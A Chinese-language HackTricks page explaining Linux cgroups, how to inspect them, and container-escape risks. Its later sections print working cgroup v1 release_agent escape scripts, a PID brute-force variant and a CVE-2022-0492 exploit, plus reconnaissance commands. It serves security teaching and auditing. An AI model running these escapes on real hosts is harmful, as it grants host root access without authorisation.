# <span class="translation-source-anchor" id="cgroups"></span>控制组

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

Linux **控制组**是内核用于将进程归组，以便进行计费、限制、优先级设置和策略执行的机制。如果说命名空间主要用于隔离资源视图，那么 cgroups 主要用于管理一组进程可以消耗这些资源的**数量** )，并在某些情况下决定它们可以与**哪些类别的资源**交互。容器始终依赖 cgroups，即使用户从不直接查看它们，因为几乎所有现代运行时都需要一种方式告诉内核：“这些进程属于这个工作负载，以下是适用于它们的资源规则。”

因此，容器引擎会将新容器放入其专属的 cgroup 子树中。进程树进入其中后，运行时便可以限制内存、限制 PID 数量、设置 CPU 使用权重、调控 I/O 并限制设备访问。在生产环境中，这对于保障多租户安全和维持基本的运维秩序都至关重要。如果容器缺少有效的资源控制，它可能会耗尽内存、让系统进程泛滥，或垄断 CPU 和 I/O，从而导致主机或相邻工作负载不稳定。

从安全角度看，cgroups 的重要性体现在两个方面。首先，资源限制配置不当或缺失会使简单直接的拒绝服务攻击成为可能。其次，某些 cgroup 功能，尤其是在较旧的 **cgroup v1** 配置中，如果允许从容器内部写入，历史上曾构成强大的逃逸手段。

## <span class="translation-source-anchor" id="v1-vs-v2"></span>v1 与 v2

目前有两种主要的 cgroup 模型。**cgroup v1** 提供多个控制器层级；较早的漏洞利用文章往往围绕其中一些奇特、有时权限过大的语义展开。**cgroup v2** 引入了更统一的层级结构，整体行为也更加清晰。现代发行版越来越倾向于使用 cgroup v2，但混合环境或旧版环境仍然存在，因此在审查实际系统时，这两种模型都仍然值得关注。

这一区别很重要，因为一些最著名的容器逃逸案例，例如滥用 cgroup v1 中的 **`release_agent`**，与旧版 cgroup 的行为密切相关。如果读者在博客上看到 cgroup 漏洞利用案例，便不加分析地将其套用到仅使用现代 cgroup v2 的系统上，很可能会误判目标系统实际可能遭受的攻击。

有关利用继承的迁移描述符滥用 cgroup v2 命名空间入口的内容，请参阅 [cgroup 命名空间](namespaces/cgroup-namespace.md#inherited-cgroup-v2-migration-descriptors)。

## <span class="translation-source-anchor" id="inspection"></span>检查

要快速查看当前 shell 所在的位置，可以运行：

```bash
cat /proc/self/cgroup
findmnt -T /sys/fs/cgroup
```

`/proc/self/cgroup` 文件会显示与当前进程关联的 cgroup 路径。在现代 cgroup v2 主机上，通常会看到一个统一条目。在较旧的主机或混合主机上，可能会看到多个 v1 控制器路径。了解路径后，就可以检查 `/sys/fs/cgroup` 下的对应文件，查看限制和当前用量。

在 cgroup v2 主机上，以下命令很有用：

```bash
ls -l /sys/fs/cgroup
cat /sys/fs/cgroup/cgroup.controllers
cat /sys/fs/cgroup/cgroup.subtree_control
```

这些文件显示了有哪些控制器，以及哪些控制器已委派给子 cgroup。对于无根环境和由 systemd 管理的环境而言，这种委派模型至关重要，因为运行时可能只能控制父级层级实际委派的那部分 cgroup 功能。

## <span class="translation-source-anchor" id="lab"></span>实验

观察 cgroup 实际运行情况的一种方法是运行一个受内存限制的容器：

```bash
docker run --rm -it --memory=256m debian:stable-slim bash
cat /proc/self/cgroup
cat /sys/fs/cgroup/memory.max 2>/dev/null || cat /sys/fs/cgroup/memory.limit_in_bytes 2>/dev/null
```

你也可以试试运行一个受 PID 数量限制的容器：

```bash
docker run --rm -it --pids-limit=64 debian:stable-slim bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
```

这些示例很有用，因为它们有助于将运行时标志与内核文件接口联系起来。运行时并非凭空强制执行规则；它会写入相关的 cgroup 设置，然后由内核对进程树实施限制。

## <span class="translation-source-anchor" id="runtime-usage"></span>运行时的使用

Docker、Podman、containerd 和 CRI-O 在正常运行过程中都会依赖 cgroup。它们的差异通常不在于是否使用 cgroup，而在于**选择哪些默认值**、**如何与 systemd 交互**、**如何实现无根委派**，以及**配置有多少由引擎层控制，又有多少由编排层控制**。

在 Kubernetes 中，资源请求和限制最终会转化为节点上的 cgroup 配置。从 Pod YAML 到内核强制执行，过程会经过 kubelet、CRI 运行时和 OCI 运行时；但最终应用规则的内核机制仍然是 cgroup。在 Incus/LXC 环境中，cgroup 的使用也十分广泛，尤其是因为系统容器通常会暴露更丰富的进程树，并且在运维方面有更多类似虚拟机的预期。

## <span class="translation-source-anchor" id="misconfigurations-and-breakouts"></span>配置错误与逃逸

cgroup 安全问题中一个经典案例是可写的 **cgroup v1 `release_agent`** 机制。在这种模型中，如果攻击者能够写入正确的 cgroup 文件、启用 `notify_on_release`，并控制存储在 `release_agent` 中的路径，那么当 cgroup 变为空时，内核最终可能会在主机的初始命名空间中执行攻击者指定的路径。这就是为什么较早的分析文章会如此关注 cgroup 控制器的可写性、挂载选项，以及命名空间和能力方面的条件。

即使无法使用 `release_agent`，cgroup 配置错误仍然不容忽视。设备访问权限设置过于宽泛，可能导致容器能够访问主机设备。缺少内存和 PID 限制，可能会让一次简单的代码执行演变成针对主机的 DoS 攻击。在无根场景中，cgroup 委派不足也可能误导防御人员，让他们以为某项限制已生效，而实际上运行时根本无法应用该限制。

### <span class="translation-source-anchor" id="release_agent-background"></span>`release_agent` 背景介绍

`release_agent` 技术仅适用于**cgroup v1**。其基本原理是：当 cgroup 中最后一个进程退出，且设置了 `notify_on_release=1` 时，内核会执行路径存储在 `release_agent` 中的程序。该程序会在**主机的初始命名空间**中执行，因此可写的 `release_agent` 才会成为容器逃逸手段。

要使该技术奏效，攻击者通常需要：

- 一个可写的 **cgroup v1** 层级
- 创建或使用子 cgroup 的能力
- 设置 `notify_on_release` 的能力
- 向 `release_agent` 写入路径的能力
- 一个从主机角度解析为可执行文件的路径

### <span class="translation-source-anchor" id="classic-poc"></span>经典 PoC

历史上的单行 PoC 如下：<sup>[[1]](#references)</sup>

```bash
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p "$d/w"
echo 1 > "$d/w/notify_on_release"
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo "$t/c" > "$d/release_agent"
cat <<'EOF' > /c
#!/bin/sh
ps aux > "$t/o"
EOF
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

此 PoC 将有效载荷路径写入 `release_agent`，触发 cgroup 释放，然后读取在主机上生成的输出文件。

### <span class="translation-source-anchor" id="readable-walk-through"></span>易读的逐步讲解

将同一思路拆分为几个步骤后，更容易理解。<sup>[[1]](#references)</sup>

1. 创建并准备一个可写的 cgroup：

```bash
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp    # or memory if available in v1
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
```

2. 找出与容器文件系统对应的主机路径：

```bash
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
```

3. 放置一个可从主机路径访问的有效载荷：

```bash
cat <<'EOF' > /cmd
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd
```

4. 清空 cgroup 以触发执行：

```bash
sh -c "echo $$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
cat /output
```

其效果是以主机 root 权限在主机端执行有效载荷。在真实攻击中，有效载荷通常会写入证明文件、生成反向 shell，或修改主机状态。

### <span class="translation-source-anchor" id="relative-path-variant-using-procpidroot"></span>使用 `/proc/<pid>/root` 的相对路径变体

在某些环境中，容器文件系统对应的主机路径并不明显，或者被存储驱动隐藏。此时，可以通过 `/proc/<pid>/root/...` 表示有效载荷路径，其中 `<pid>` 是属于当前容器中某个进程的主机 PID。这就是相对路径暴力破解变体的基础：<sup>[[2]](#references)</sup>

```bash
#!/bin/sh

OUTPUT_DIR="/"
MAX_PID=65535
CGROUP_NAME="xyx"
CGROUP_MOUNT="/tmp/cgrp"
PAYLOAD_NAME="${CGROUP_NAME}_payload.sh"
PAYLOAD_PATH="${OUTPUT_DIR}/${PAYLOAD_NAME}"
OUTPUT_NAME="${CGROUP_NAME}_payload.out"
OUTPUT_PATH="${OUTPUT_DIR}/${OUTPUT_NAME}"

sleep 10000 &

cat > ${PAYLOAD_PATH} << __EOF__
#!/bin/sh
OUTPATH=\$(dirname \$0)/${OUTPUT_NAME}
ps -eaf > \${OUTPATH} 2>&1
__EOF__

chmod a+x ${PAYLOAD_PATH}

mkdir ${CGROUP_MOUNT}
mount -t cgroup -o memory cgroup ${CGROUP_MOUNT}
mkdir ${CGROUP_MOUNT}/${CGROUP_NAME}
echo 1 > ${CGROUP_MOUNT}/${CGROUP_NAME}/notify_on_release

TPID=1
while [ ! -f ${OUTPUT_PATH} ]
do
  if [ $((${TPID} % 100)) -eq 0 ]
  then
    echo "Checking pid ${TPID}"
    if [ ${TPID} -gt ${MAX_PID} ]
    then
      echo "Exiting at ${MAX_PID}"
      exit 1
    fi
  fi
  echo "/proc/${TPID}/root${PAYLOAD_PATH}" > ${CGROUP_MOUNT}/release_agent
  sh -c "echo \$\$ > ${CGROUP_MOUNT}/${CGROUP_NAME}/cgroup.procs"
  TPID=$((${TPID} + 1))
done

sleep 1
cat ${OUTPUT_PATH}
```

这里的关键技巧并非暴力破解本身，而是路径形式：`/proc/<pid>/root/...` 使内核能够从主机命名空间解析容器文件系统内的文件，即使事先不知道直接的主机存储路径也是如此。

### <span class="translation-source-anchor" id="cve-2022-0492-variant"></span>CVE-2022-0492 变体

2022 年，CVE-2022-0492 表明，向 cgroup v1 中的 `release_agent` 写入时，没有正确检查 **初始** 用户命名空间中的 `CAP_SYS_ADMIN` 权限。这使得在易受攻击的内核上，该技术更容易实现，因为只要容器进程能够挂载 cgroup 层级，即使它在主机用户命名空间中尚未拥有特权，也能写入 `release_agent`。<sup>[[3]](#references)</sup>

最小化利用：

```bash
apk add --no-cache util-linux
unshare -UrCm sh -c '
  mkdir /tmp/c
  mount -t cgroup -o memory none /tmp/c
  echo 1 > /tmp/c/notify_on_release
  echo /proc/self/exe > /tmp/c/release_agent
  (sleep 1; echo 0 > /tmp/c/cgroup.procs) &
  while true; do sleep 1; done
'
```

在易受攻击的内核上，主机将以主机 root 权限执行 `/proc/self/exe`。

若要实际利用，首先检查环境是否仍暴露可写的 cgroup v1 路径或危险的设备访问权限：

```bash
mount | grep cgroup
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null -exec ls -l {} \;
find /sys/fs/cgroup -maxdepth 3 -writable 2>/dev/null | head -n 50
ls -l /dev | head -n 50
```

如果存在 `release_agent` 且可写，那么你已经处于传统逃逸的风险范围内：

```bash
find /sys/fs/cgroup -maxdepth 3 -name notify_on_release 2>/dev/null
find /sys/fs/cgroup -maxdepth 3 -name cgroup.procs 2>/dev/null | head
```

如果 cgroup 路径本身无法实现逃逸，下一个常见的实际用途通常是拒绝服务或侦察：

```bash
cat /sys/fs/cgroup/pids.max 2>/dev/null
cat /sys/fs/cgroup/memory.max 2>/dev/null
cat /sys/fs/cgroup/cpu.max 2>/dev/null
```

这些命令可以快速判断工作负载是否有条件执行 fork 炸弹、大量消耗内存，或滥用可写的旧版 cgroup 接口。

## <span class="translation-source-anchor" id="checks"></span>检查

审查目标时，检查 cgroup 的目的是了解正在使用哪种 cgroup 模型、容器能否看到可写的控制器路径，以及 `release_agent` 等旧式逃逸原语是否与当前情况有关。

```bash
cat /proc/self/cgroup                                      # Current process cgroup placement
mount | grep cgroup                                        # cgroup v1/v2 mounts and mount options
find /sys/fs/cgroup -maxdepth 3 -name release_agent 2>/dev/null   # Legacy v1 breakout primitive
cat /proc/1/cgroup                                         # Compare with PID 1 / host-side process layout
```

这里值得关注的是：

- 如果 `mount | grep cgroup` 显示 **cgroup v1**，那么旧版逃逸分析就更值得参考。
- 如果 `release_agent` 存在且可访问，就值得立即深入调查。
- 如果可见的 cgroup 层级可写，而且容器还拥有强大的能力，那么就应更仔细地审查该环境。

如果发现 **cgroup v1**、可写的控制器挂载点，并且容器还拥有强大的能力或 seccomp/AppArmor 保护薄弱，那么这种组合值得仔细关注。cgroups 常被视为枯燥的资源管理话题，但从历史上看，它们曾出现在一些最具启发性的容器逃逸链中；原因恰恰在于，“资源控制”与“影响主机”之间的界限并不总像人们想象的那样清晰。

## <span class="translation-source-anchor" id="runtime-defaults"></span>运行时默认设置

| 运行时 / 平台 | 默认状态 | 默认行为 | 常见的手动弱化方式 |
| --- | --- | --- | --- |
| Docker 引擎 | 默认启用 | 容器会自动加入 cgroup；除非通过标志设置，否则资源限制为可选项 | 省略 `--memory`、`--pids-limit`、`--cpus`、`--blkio-weight`；`--device`；`--privileged` |
| Podman | 默认启用 | `--cgroups=enabled` 为默认值；cgroup 命名空间的默认值因 cgroup 版本而异（cgroup v2 中为 `private`，某些 cgroup v1 配置中为 `host`） | `--cgroups=disabled`、`--cgroupns=host`、放宽设备访问限制、`--privileged` |
| Kubernetes | 默认通过运行时启用 | Pod 和容器由节点运行时置于 cgroup 中；细粒度资源控制取决于 `resources.requests` / `resources.limits` | 未设置资源请求/限制、特权设备访问、主机级运行时配置错误 |
| containerd / CRI-O | 默认启用 | cgroup 属于常规生命周期管理的一部分 | 直接修改运行时配置以放宽设备控制，或暴露可写的旧版 cgroup v1 接口 |

重要的区别在于，**cgroup 的存在**通常是默认的，而**有用的资源限制**往往是可选的，除非显式配置。



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [了解 Docker 容器逃逸](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/)
- [2] [特权容器逃逸——Control Groups release_agent](https://blog.ajxchapman.com/posts/2020/11/19/privileged-container-escape.html)
- [3] [影响 Cgroups 的 Linux 新漏洞 CVE-2022-0492：容器能否逃逸？](https://unit42.paloaltonetworks.com/cve-2022-0492-cgroups/)
{{#include ../../../../banners/hacktricks-training.md}}
